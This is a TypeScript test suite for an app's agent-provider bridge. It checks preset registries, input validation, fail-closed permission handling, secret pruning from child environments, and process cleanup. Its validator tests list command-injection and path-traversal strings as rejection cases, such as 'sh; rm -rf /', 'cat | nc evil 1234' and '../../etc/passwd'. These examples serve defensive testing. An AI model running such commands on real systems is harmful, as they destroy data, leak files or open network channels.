import test from "node:test";
import assert from "node:assert/strict";
import { chmodSync, existsSync, mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import {
  ACP_PRESETS,
  probeAcpRegistry,
  resolveAcpTarget,
  validateCustomAcpArgs,
  validateCustomAcpCommand,
} from "../bridge/acpRegistry.ts";
import {
  buildClaudeCliArgs,
  denyAcpPermissionRequest,
  parseClaudeCliVersion,
} from "../bridge/acp.ts";
import {
  activeProviderId,
  allProviderStatuses,
  createAcpProvider,
  readAcpConfig,
  resolveProvider,
  summarizeAcpStatus,
} from "../bridge/providers/index.ts";
import {
  RuntimeConfigError,
  readRuntimeConfig,
  updateRuntimeSettings,
} from "../bridge/runtimeConfig.ts";
import type { Command } from "../src/protocol.ts";
import { statuses } from "../src/protocol.ts";
import type { StreamEvent } from "../src/ui/stream.ts";

const MOCK_ACP_AGENT = resolve("tests/fixtures/mockAcpAgent.mjs");
const BASE_COMMAND: Command = {
  provider: "codex",
  lang: "en",
  text: "Build a sprint tracker",
  today: "2026-12-24",
  activePlan: null,
  activeList: null,
  plans: [],
  lists: [],
};

function makeTmpDir(prefix: string): string {
  return mkdtempSync(join(tmpdir(), prefix));
}

function isPidAlive(pid: number): boolean {
  try {
    process.kill(pid, 0);
    return true;
  } catch {
    return false;
  }
}

test("ACP curated registry defines 15 official presets cleanly with zero auto-download runners", () => {
  assert.equal(ACP_PRESETS.length, 15);
  const ids = new Set<string>(ACP_PRESETS.map((p) => p.id));
  assert.equal(ids.size, 15);

  const expectedIds = [
    "claude-acp",
    "antigravity-acp",
    "codex-acp",
    "cursor",
    "grok-build",
    "muse-code",
    "opencode",
    "minimax-code",
    "mimo-code",
    "amp-acp",
    "qwen-code",
    "codebuddy-code",
    "kimi-code",
    "gemini",
    "github-copilot-cli",
  ];
  for (const id of expectedIds) {
    assert.ok(ids.has(id), `Missing curated ACP preset: ${id}`);
  }

  for (const preset of ACP_PRESETS) {
    assert.ok(preset.name.length > 0);
    assert.ok(preset.vendor.length > 0);
    assert.ok(preset.registryId.length > 0);
    assert.ok(preset.installHint.length > 0);
    assert.ok(preset.candidates.length >= 1);
    for (const c of preset.candidates) {
      assert.ok(
        !["npx", "uvx", "pnpx", "bunx"].includes(c.binary),
        `Preset ${preset.id} must never auto-run ${c.binary}`,
      );
    }
  }
});

test("Custom ACP command & args validator rejects shell injection, traversal, control chars, and npx/uvx", () => {
  assert.deepEqual(validateCustomAcpCommand("/usr/local/bin/my-acp"), {
    ok: true,
    command: "/usr/local/bin/my-acp",
  });
  assert.deepEqual(validateCustomAcpCommand("opencode"), {
    ok: true,
    command: "opencode",
  });
  assert.deepEqual(validateCustomAcpArgs(["acp", "--stdio", "--mode=fast"]), {
    ok: true,
    args: ["acp", "--stdio", "--mode=fast"],
  });

  for (const badCmd of [
    "sh; rm -rf /",
    "cat | nc evil 1234",
    "$(whoami)",
    "`id`",
    "../evil-bin",
    "/usr/bin/../../bin/sh",
    "npx",
    "/usr/local/bin/uvx",
    "cmd with spaces",
    "bad\nline",
  ]) {
    const res = validateCustomAcpCommand(badCmd);
    assert.equal(res.ok, false, `Expected command to be rejected: ${badCmd}`);
  }

  for (const badArgs of [
    ["--acp;id"],
    ["$(touch /tmp/pwn)"],
    ["../../etc/passwd"],
    ["arg with space"],
    ["ok", "bad\u0000null"],
  ]) {
    const res = validateCustomAcpArgs(badArgs);
    assert.equal(res.ok, false, `Expected args to be rejected: ${JSON.stringify(badArgs)}`);
  }
});

test("denyAcpPermissionRequest always denies fail-closed (selects reject option or returns cancelled)", () => {
  const withReject = denyAcpPermissionRequest({
    sessionId: "s1",
    toolCall: { toolCallId: "tc1" },
    options: [
      { optionId: "allow", name: "Allow", kind: "allow_once" },
      { optionId: "deny", name: "Deny", kind: "reject_once" },
    ],
  });
  assert.deepEqual(withReject, {
    outcome: { outcome: "selected", optionId: "deny" },
  });

  const allowOnly = denyAcpPermissionRequest({
    sessionId: "s1",
    toolCall: { toolCallId: "tc2" },
    options: [{ optionId: "allow", name: "Allow", kind: "allow_always" }],
  });
  assert.deepEqual(allowOnly, {
    outcome: { outcome: "cancelled" },
  });
});

test("Real @agentclientprotocol/sdk loopback: fail-closed read-only host + live streaming Op Patch + usage + env isolation", async () => {
  const tmp = makeTmpDir("unapp-acp-loopback-");
  const auditFile = join(tmp, "audit.json");
  try {
    const env: NodeJS.ProcessEnv = {
      ...process.env,
      UNAPP_API_KEY: "super-secret-must-not-leak",
      UNAPP_ACCESS_TOKEN: "access-token-must-not-leak",
      GITHUB_TOKEN: "ghp_must_not_leak",
    };
    const provider = createAcpProvider(
      {
        agentId: "custom",
        customCommand: process.execPath,
        customArgs: [MOCK_ACP_AGENT, "--mode=stream", `--audit=${auditFile}`],
        model: "mock-fast",
      },
      env,
    );

    const status = await provider.status(AbortSignal.timeout(5000));
    assert.equal(status.id, "acp");
    assert.equal(status.available, true);
    assert.equal(status.streamingOps, true);

    const events: StreamEvent[] = [];
    const timestamps: number[] = [];
    let reportedUsage = "";

    await provider.inferStream(
      BASE_COMMAND,
      {
        runId: "run-acp-1",
        surfaceId: "00000000-0000-4000-8000-000000000011",
        baseRevision: 0,
        lang: "en",
      },
      (ev) => {
        events.push(ev);
        timestamps.push(Date.now());
      },
      AbortSignal.timeout(10000),
      (u) => {
        reportedUsage = u;
      },
    );

    assert.equal(events[0]?.type, "start");
    const opEvents = events.filter((e) => e.type === "op");
    assert.equal(opEvents.length, 4, "Should stream all 4 NDJSON UI ops incrementally");
    assert.equal(events.at(-1)?.type, "commit");
    assert.ok(reportedUsage.includes('"input_tokens":64'));

    // Verify incremental arrival (not buffered until end)
    assert.ok(
      timestamps[timestamps.length - 1] - timestamps[0] >= 25,
      "Ops should arrive incrementally during streaming",
    );

    // Inspect agent-side security audit record
    const audit = JSON.parse(readFileSync(auditFile, "utf8"));
    assert.deepEqual(audit.initializedCapabilities.fs, {
      readTextFile: false,
      writeTextFile: false,
    });
    assert.equal(audit.initializedCapabilities.terminal, false);
    assert.notEqual(audit.initializedCapabilities.auth?.terminal, true);
    assert.deepEqual(audit.permissionResponse, {
      outcome: { outcome: "selected", optionId: "reject-once" },
    });
    assert.equal(audit.fsWriteRejected, true);
    assert.equal(audit.terminalCreateRejected, true);
    assert.deepEqual(audit.modelOptionRequested, {
      configId: "model",
      value: "mock-fast",
    });

    // Verify isolated empty temp cwd & pruned env (zero leaked UnApp secrets)
    assert.ok(audit.cwd.includes("unapp-acp-run-"), `Unexpected cwd: ${audit.cwd}`);
    assert.equal(existsSync(audit.cwd), false, "Isolated temp cwd must be removed after run");
    assert.ok(!audit.envKeys.includes("UNAPP_API_KEY"));
    assert.ok(!audit.envKeys.includes("UNAPP_ACCESS_TOKEN"));
    assert.ok(!audit.envKeys.includes("GITHUB_TOKEN"));
    assert.equal(isPidAlive(audit.pid), false, "Child process must be terminated cleanly");
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("Real @agentclientprotocol/sdk loopback: infer() validates structured intent and rejects malicious ops", async () => {
  const provider = createAcpProvider({
    agentId: "custom",
    customCommand: process.execPath,
    customArgs: [MOCK_ACP_AGENT, "--mode=intent"],
  });

  const result = (await provider.infer(
    BASE_COMMAND,
    AbortSignal.timeout(10000),
  )) as { intent: { action: string; spec: { title: string } } };
  assert.equal(result.intent.action, "design");
  assert.equal(result.intent.spec.title, "ACP Task Tracker");

  const maliciousProvider = createAcpProvider({
    agentId: "custom",
    customCommand: process.execPath,
    customArgs: [MOCK_ACP_AGENT, "--mode=malicious"],
  });
  await assert.rejects(
    () =>
      maliciousProvider.inferStream(
        BASE_COMMAND,
        {
          runId: "run-acp-mal",
          surfaceId: "00000000-0000-4000-8000-000000000012",
          baseRevision: 0,
          lang: "en",
        },
        () => {},
        AbortSignal.timeout(10000),
      ),
    (err: unknown) => (err as { code?: string })?.code === "invalid",
  );
});

test("Real @agentclientprotocol/sdk loopback: AbortSignal sends session/cancel and SIGKILLs process group with zero zombies", async () => {
  const tmp = makeTmpDir("unapp-acp-abort-");
  const auditFile = join(tmp, "abort-audit.json");
  try {
    const provider = createAcpProvider({
      agentId: "custom",
      customCommand: process.execPath,
      customArgs: [MOCK_ACP_AGENT, "--mode=hang", `--audit=${auditFile}`],
    });
    const controller = new AbortController();

    const runPromise = provider.inferStream(
      BASE_COMMAND,
      {
        runId: "run-acp-abort",
        surfaceId: "00000000-0000-4000-8000-000000000013",
        baseRevision: 0,
        lang: "en",
      },
      () => {},
      controller.signal,
    );

    // Wait until the mock agent has completed initialize, newSession, and entered prompt hang
    const startWait = Date.now();
    let promptStarted = false;
    while (!promptStarted && Date.now() - startWait < 5000) {
      if (existsSync(auditFile)) {
        try {
          const snap = JSON.parse(readFileSync(auditFile, "utf8"));
          if (snap.permissionResponse !== null) promptStarted = true;
        } catch {
          /* partial write */
        }
      }
      if (!promptStarted) await new Promise((r) => setTimeout(r, 25));
    }
    assert.ok(promptStarted, "Mock ACP agent did not enter prompt phase in time");

    controller.abort();
    await runPromise;

    // Allow SIGKILL reaper a tiny moment
    await new Promise((r) => setTimeout(r, 120));
    const audit = JSON.parse(readFileSync(auditFile, "utf8"));
    assert.equal(audit.cancelReceived, true, "Agent should receive ACP session/cancel before SIGKILL");
    assert.equal(isPidAlive(audit.pid), false, "Aborted ACP child process must not remain alive");
    assert.equal(existsSync(audit.cwd), false, "Aborted temp cwd must be cleaned up");
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("Claude CLI read-only fallback: args construction, --version probe, and stream-json parsing", async () => {
  const args = buildClaudeCliArgs({
    prompt: "hello",
    schemaJson: '{"type":"object"}',
    model: "claude-sonnet-4-6",
  });
  assert.ok(args.includes("-p"));
  assert.ok(args.includes("--output-format"));
  assert.ok(args.includes("stream-json"));
  assert.ok(args.includes("--verbose"));
  const toolsIdx = args.indexOf("--tools");
  assert.ok(toolsIdx >= 0 && args[toolsIdx + 1] === "", 'Must pass --tools "" to disable all tools');
  assert.ok(args.includes("--json-schema"));
  assert.ok(args.includes("--model"));
  assert.ok(args.includes("claude-sonnet-4-6"));

  // Unsafe model characters are ignored
  const unsafeArgs = buildClaudeCliArgs({
    prompt: "hello",
    schemaJson: "{}",
    model: "sonnet;rm -rf /",
  });
  assert.ok(!unsafeArgs.includes("--model"));
  assert.equal(parseClaudeCliVersion("2.1.89 (Claude Code)\n"), "2.1.89");

  // End-to-end mock claude CLI script in isolated temp dir
  const tmp = makeTmpDir("unapp-mock-claude-");
  const mockClaude = join(tmp, "claude");
  const argsLog = join(tmp, "argv.json");
  writeFileSync(
    mockClaude,
    `#!/usr/bin/env node
const fs = require("node:fs");
if (process.argv.includes("--version")) {
  console.log("2.1.89 (Claude Code)");
  process.exit(0);
}
fs.writeFileSync(${JSON.stringify(argsLog)}, JSON.stringify({
  argv: process.argv.slice(2),
  cwd: process.cwd(),
  envKeys: Object.keys(process.env).sort(),
}));
const op1 = JSON.stringify({ op: "initSkeleton", title: "Claude Fallback App", layout: "table", fields: [{ id: "name", label: "Name", type: "text", required: true, options: [] }] }) + "\\n";
const op2 = JSON.stringify({ op: "addMetric", metric: { id: "totalItems", label: "Items", op: "count", field: null, where: null, equals: null, minus: null } }) + "\\n";
console.log(JSON.stringify({ type: "stream_event", event: { type: "content_block_delta", delta: { type: "text_delta", text: op1 } } }));
console.log(JSON.stringify({ type: "stream_event", event: { type: "content_block_delta", delta: { type: "text_delta", text: op2 } } }));
console.log(JSON.stringify({ type: "result", subtype: "success", usage: { input_tokens: 30, output_tokens: 15 } }));
`,
    { mode: 0o755 },
  );
  chmodSync(mockClaude, 0o755);

  try {
    const isolatedEnv: NodeJS.ProcessEnv = {
      PATH: tmp,
      HOME: tmp,
      UNAPP_ACP_AGENT: "claude-acp",
      UNAPP_CLAUDE_BIN: mockClaude,
      UNAPP_API_KEY: "secret-should-not-leak",
    };
    const summary = await summarizeAcpStatus(
      AbortSignal.timeout(5000),
      undefined,
      isolatedEnv,
    );
    assert.equal(summary.available, true);
    assert.equal(summary.activeAgentId, "claude-acp");
    assert.match(summary.detail, /2\.1\.89/);

    const provider = createAcpProvider(undefined, isolatedEnv);
    const events: StreamEvent[] = [];
    await provider.inferStream(
      BASE_COMMAND,
      {
        runId: "run-claude-fb",
        surfaceId: "00000000-0000-4000-8000-000000000014",
        baseRevision: 0,
        lang: "en",
      },
      (ev) => events.push(ev),
      AbortSignal.timeout(8000),
    );
    assert.equal(events[0]?.type, "start");
    assert.equal(events.filter((e) => e.type === "op").length, 2);
    assert.equal(events.at(-1)?.type, "commit");

    const captured = JSON.parse(readFileSync(argsLog, "utf8"));
    const tIdx = captured.argv.indexOf("--tools");
    assert.ok(tIdx >= 0 && captured.argv[tIdx + 1] === "");
    assert.ok(captured.cwd.includes("unapp-claude-stream-"));
    assert.equal(existsSync(captured.cwd), false);
    assert.ok(!captured.envKeys.includes("UNAPP_API_KEY"));
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("Runtime config persists ACP settings with 0600 permissions and blocks unsafe custom commands", () => {
  const tmp = makeTmpDir("unapp-acp-cfg-");
  const cfgPath = join(tmp, "runtime.json");
  const env: NodeJS.ProcessEnv = { UNAPP_RUNTIME_CONFIG: cfgPath };
  try {
    updateRuntimeSettings(
      {
        activeProvider: "acp",
        acp: {
          agentId: "antigravity-acp",
          model: "gemini-4-neon",
        },
      },
      env,
    );

    const saved = readRuntimeConfig(env);
    assert.equal(saved.activeProvider, "acp");
    assert.equal(saved.acp?.agentId, "antigravity-acp");
    assert.equal(saved.acp?.model, "gemini-4-neon");
    assert.equal(statSync(cfgPath).mode & 0o777, 0o600);
    assert.equal(activeProviderId(env), "acp");
    assert.equal(resolveProvider(undefined, env).id, "acp");
    assert.equal(readAcpConfig(env).agentId, "antigravity-acp");

    assert.throws(
      () =>
        updateRuntimeSettings(
          { acp: { agentId: "custom", customCommand: "sh; echo pwn" } },
          env,
        ),
      (err: unknown) => err instanceof RuntimeConfigError && err.code === "invalid_input",
    );
    assert.throws(
      () =>
        updateRuntimeSettings(
          { acp: { agentId: "custom", customCommand: "npx" } },
          env,
        ),
      (err: unknown) => err instanceof RuntimeConfigError && err.code === "invalid_input",
    );
    assert.throws(
      () =>
        updateRuntimeSettings(
          {
            acp: {
              agentId: "custom",
              customCommand: "/usr/local/bin/my-acp",
              customArgs: ["--ok", "../../etc/passwd"],
            },
          },
          env,
        ),
      (err: unknown) => err instanceof RuntimeConfigError && err.code === "invalid_input",
    );

    // Missing binary resolves cleanly as unavailable with installHint (never downloads)
    const missing = resolveAcpTarget(
      { agentId: "opencode" },
      { env: { PATH: tmp }, home: tmp, exists: () => false },
    );
    assert.equal(missing.found, false);
    assert.ok(missing.installHint.includes("opencode"));
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test("Local read-only probe detects installed host CLIs and validates /api/status schema with zero inference", async () => {
  const detected = probeAcpRegistry();
  const byId = new Map(detected.map((p) => [p.id, p]));
  assert.equal(detected.length, 15);
  const installedIds = detected.filter((p) => p.installed).map((p) => p.id);

  const statusPayload = await allProviderStatuses(AbortSignal.timeout(8000));
  assert.equal(statusPayload.acp.installedCount, installedIds.length);
  assert.deepEqual(statusPayload.acp.installedAgents, installedIds);
  assert.equal(statusPayload.providers.acp.available, statusPayload.acp.available);
  assert.equal(statusPayload.providers.acp.streamingOps, true);
  if (installedIds.length === 0) {
    assert.equal(statusPayload.acp.available, false);
  }
  if (byId.get("antigravity-acp")?.installed) {
    assert.ok(statusPayload.acp.installedAgents.includes("antigravity-acp"));
  }
  if (byId.get("claude-acp")?.installed) {
    assert.ok(statusPayload.acp.installedAgents.includes("claude-acp"));
  }

  // Ensure /api/status response strictly conforms to src/protocol.ts statuses schema
  const parsed = statuses.safeParse(statusPayload);
  assert.equal(parsed.success, true, `statuses schema mismatch: ${JSON.stringify(parsed)}`);
});
